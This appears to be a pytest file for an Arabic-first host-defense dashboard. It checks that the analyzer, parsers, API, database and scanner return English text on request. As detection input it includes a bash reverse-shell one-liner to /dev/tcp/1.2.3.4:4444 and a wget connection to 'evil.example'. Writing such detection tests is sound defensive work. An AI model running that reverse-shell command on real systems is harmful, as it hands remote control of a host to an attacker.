"""English rendering of dynamic backend text (i18n batch 2)."""
import json
import re
import sqlite3

from fastapi.testclient import TestClient

from app import analyzer, analyzer_en, config, db, insights, parsers, scanner, services
from app.main import app

_ARABIC = re.compile(r"[\u0600-\u06FF]")
client = TestClient(app)


def test_every_rule_has_english_text():
    ids = [r["id"] for r in analyzer.RULES]
    assert set(ids) <= set(analyzer_en.RULES)
    for rid in (*ids, "external_conn", "osquery_process"):
        en = analyzer_en.RULES[rid]
        for f in ("title", "why", "action"):
            assert en[f] and not _ARABIC.search(en[f]), (rid, f)
    assert not _ARABIC.search(" ".join(analyzer_en.VERDICT.values()))
    for steps in analyzer_en.NEXT_STEPS.values():
        assert steps and all(not _ARABIC.search(s) for s in steps)


def test_analyze_english_and_arabic_default():
    text = "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\npid=4242 ESTAB 1.2.3.4:4444"
    ar = analyzer.analyze(text)
    en = analyzer.analyze(text, "en")
    assert ar["verdict"] == en["verdict"] == "malicious"
    assert _ARABIC.search(ar["verdict_label"]) and not _ARABIC.search(en["verdict_label"])
    assert _ARABIC.search(ar["summary"]) and not _ARABIC.search(en["summary"])
    assert all(not _ARABIC.search(s) for s in en["next_steps"])
    assert all(not _ARABIC.search(f["title"] + f["why"] + f["action"]) for f in en["findings"])
    assert any(f["id"] == "reverse_shell" for f in en["findings"])
    assert any(f["id"] == "external_conn" for f in en["findings"])
    assert en["commands"] and all(not _ARABIC.search(c["label"]) for c in en["commands"])
    assert any("Kill process 4242" in c["label"] for c in en["commands"])
    assert [c["cmd"] for c in ar["commands"]] == [c["cmd"] for c in en["commands"]]
    assert any(_ARABIC.search(c["label"]) for c in ar["commands"])


def test_analyze_english_osquery_facts():
    benign = {"pid": "91", "parent": "1", "name": "firefox", "path": "/usr/lib/firefox/firefox",
              "cmdline": "/usr/lib/firefox/firefox", "username": "station313", "uid": "1000", "euid": "1000", "cwd": "/home/station313"}
    clean = analyzer.analyze(json.dumps(benign), "en")
    assert clean["verdict"] == "clean"
    assert "osquery process card" in clean["summary"]
    assert not _ARABIC.search(clean["summary"])

    unknown = {"pid": "77", "parent": "1", "name": "python3", "path": "/tmp/x.py",
               "cmdline": "python3 /tmp/x.py", "username": "", "uid": "", "euid": ""}
    out = analyzer.analyze(json.dumps(unknown), "en")
    card = next(f for f in out["findings"] if f["id"] == "osquery_process")
    assert "unknown user" in " ".join(card["evidence"])
    assert not _ARABIC.search(json.dumps(card, ensure_ascii=False))
    assert out["verdict"] == "review" and any(f["id"] == "temp_exec" for f in out["findings"])


def test_api_analyze_and_sources_english(token_headers):
    en_h = {**token_headers, "Accept-Language": "en"}
    r = client.post("/api/analyze", json={"text": "bash -i"}, headers=en_h)
    assert r.status_code == 200 and not _ARABIC.search(r.json()["verdict_label"])
    ar = client.post("/api/analyze", json={"text": "bash -i"}, headers=token_headers).json()
    assert _ARABIC.search(ar["verdict_label"])
    by_query = client.post("/api/analyze?lang=en", json={"text": "bash -i"}, headers=token_headers).json()
    assert by_query["verdict_label"] == r.json()["verdict_label"]
    bad = client.post("/api/analyze", json={"text": " "}, headers=en_h)
    assert bad.status_code == 422 and not _ARABIC.search(bad.json()["detail"])

    src = client.get("/api/sources", headers=en_h).json()["sources"]
    for s in src:
        assert s["label"] and not _ARABIC.search(s["label"] + s["purpose"]), s["name"]
    src_ar = client.get("/api/sources", headers=token_headers).json()["sources"]
    assert any(_ARABIC.search(s["purpose"]) for s in src_ar)


def test_api_overview_and_services_english(token_headers, monkeypatch):
    en_h = {**token_headers, "Accept-Language": "en"}
    ov = client.get("/api/overview", headers=en_h).json()
    assert ov["score"]["label"] and not _ARABIC.search(ov["score"]["label"] + ov["score"]["formula"])
    monkeypatch.setattr(services, "_systemctl", lambda *a, **k: (0, "LoadState=loaded\nActiveState=active\n", ""))
    svcs = client.get("/api/services", headers=en_h).json()["services"]
    assert all(not _ARABIC.search(s["label"] + s["purpose"]) for s in svcs)
    ar = client.get("/api/services", headers=token_headers).json()["services"]
    assert any(_ARABIC.search(s["purpose"]) for s in ar)
    err = client.post("/api/services/nope/restart", headers=en_h)
    assert err.status_code == 404 and not _ARABIC.search(err.json()["detail"])
    missing = client.get("/api/events/999999", headers=en_h)
    assert missing.status_code == 404 and not _ARABIC.search(missing.json()["detail"])


def test_parsers_provide_english_title_and_summary():
    cases = [
        parsers.normalize_opensnitch(json.dumps({"process": "curl", "dstHost": "example.com", "dstPort": 443, "action": "allow"})),
        parsers.normalize_opensnitch("connection action=deny process=wget dst=evil.example"),
        parsers.normalize_crowdsec_decision({"value": "1.2.3.4", "scenario": "crowdsecurity/ssh-bf", "type": "ban", "simulated": True}),
        parsers.normalize_osquery_outbound({"name": "bash", "pid": 9, "remote_address": "1.2.3.4", "remote_port": 4444, "cmdline": "bash -i"}, suspicious=True),
        parsers.normalize_osquery_outbound({"name": "curl", "pid": 9, "remote_address": "1.2.3.4", "remote_port": 443}, suspicious=False),
        parsers.normalize_yara_hit({"rule": {"identifier": "TestRule"}}, "/tmp/x"),
        parsers.normalize_aide_report("/var/log/aide", "found differences\nf++++++++++++++++++: /etc/passwd"),
        parsers.normalize_update_available({"package": "falco", "installed": "1", "candidate": "2", "security": True}),
        parsers.normalize_update_version_change({"package": "falco", "from": "1", "to": "2"}),
        parsers.normalize_panel_update({"latest": "1.1.0", "current": "1.0.0", "url": "https://example.invalid"}),
        parsers.normalize_update_check_failed("apt lock", "2026-12-27"),
    ]
    for ev in cases:
        assert ev and ev.get("title_en") and ev.get("title_en") != ev["title"], ev
        assert not _ARABIC.search(ev["title_en"]), ev["title_en"]
        assert _ARABIC.search(ev["title"]), ev["title"]
        if ev.get("summary_en"):
            assert not _ARABIC.search(ev["summary_en"]), ev["summary_en"]


def test_update_titles_contain_no_arabic_for_composed_values():
    ev = parsers.normalize_update_available({"package": "falco", "installed": "1.0", "candidate": "1.1", "security": False})
    assert ev["title_en"] == "Update available: falco 1.0 ← 1.1"
    p = parsers.normalize_panel_update({"latest": "1.1.0", "current": "1.0.0", "url": "https://x"})
    assert p["title_en"] == "Newer Defense Panel release available: v1.1.0"
    assert "releases page" in p["summary_en"]


def test_db_stores_english_columns_and_migrates_old_schema(tmp_path, monkeypatch):
    db.init_db()
    ev = parsers.normalize_yara_hit({"rule": {"identifier": "R"}}, "/tmp/f")
    assert db.insert_event(ev)
    total, items = db.list_events(source="yara")
    assert total == 1 and items[0]["title_en"] == "YARA match: R"
    en = insights.store.enrich(dict(items[0]), "en")
    assert en["title"] == "YARA match: R"
    ar = insights.store.enrich(dict(items[0]), "ar")
    assert _ARABIC.search(ar["title"])
    assert db.list_events(q="YARA match")[0] == 1

    old = tmp_path / "old.db"
    con = sqlite3.connect(old)
    con.executescript(
        """CREATE TABLE events (
            id INTEGER PRIMARY KEY AUTOINCREMENT, fp TEXT UNIQUE NOT NULL, ts TEXT NOT NULL,
            ingested_at TEXT NOT NULL, source TEXT NOT NULL, severity TEXT NOT NULL,
            rule_id TEXT NOT NULL, title TEXT NOT NULL, summary TEXT NOT NULL,
            entity TEXT, insight_key TEXT, raw TEXT NOT NULL, ack INTEGER NOT NULL DEFAULT 0);"""
    )
    con.execute(
        "INSERT INTO events (fp, ts, ingested_at, source, severity, rule_id, title, summary, raw)"
        " VALUES ('f','t','t','updates','low','updates:check_failed','فشل فحص التحديثات','فشل','{}')"
    )
    con.commit()
    con.close()
    monkeypatch.setattr(config, "DB_FILE", old)
    db.init_db()
    con = sqlite3.connect(old)
    cols = {r[1] for r in con.execute("PRAGMA table_info(events)").fetchall()}
    con.close()
    assert {"title_en", "summary_en"} <= cols
    _t, rows = db.list_events(source="updates")
    legacy = insights.store.enrich(dict(rows[0]), "en")
    assert legacy["title"] == "فشل فحص التحديثات"  # legacy row falls back to Arabic


def test_scanner_errors_are_english(monkeypatch):
    monkeypatch.setattr(scanner, "yr_binary", lambda: None)
    ar = scanner.scan_path("/tmp/nope")
    en = scanner.scan_path("/tmp/nope", lang="en")
    assert _ARABIC.search(ar["error"]) and not _ARABIC.search(en["error"])
    monkeypatch.setattr(scanner, "yr_binary", lambda: "/usr/local/bin/yr")
    en2 = scanner.scan_path("/tmp/definitely-missing-path-xyz", lang="en")
    assert "Path not found" in en2["error"]
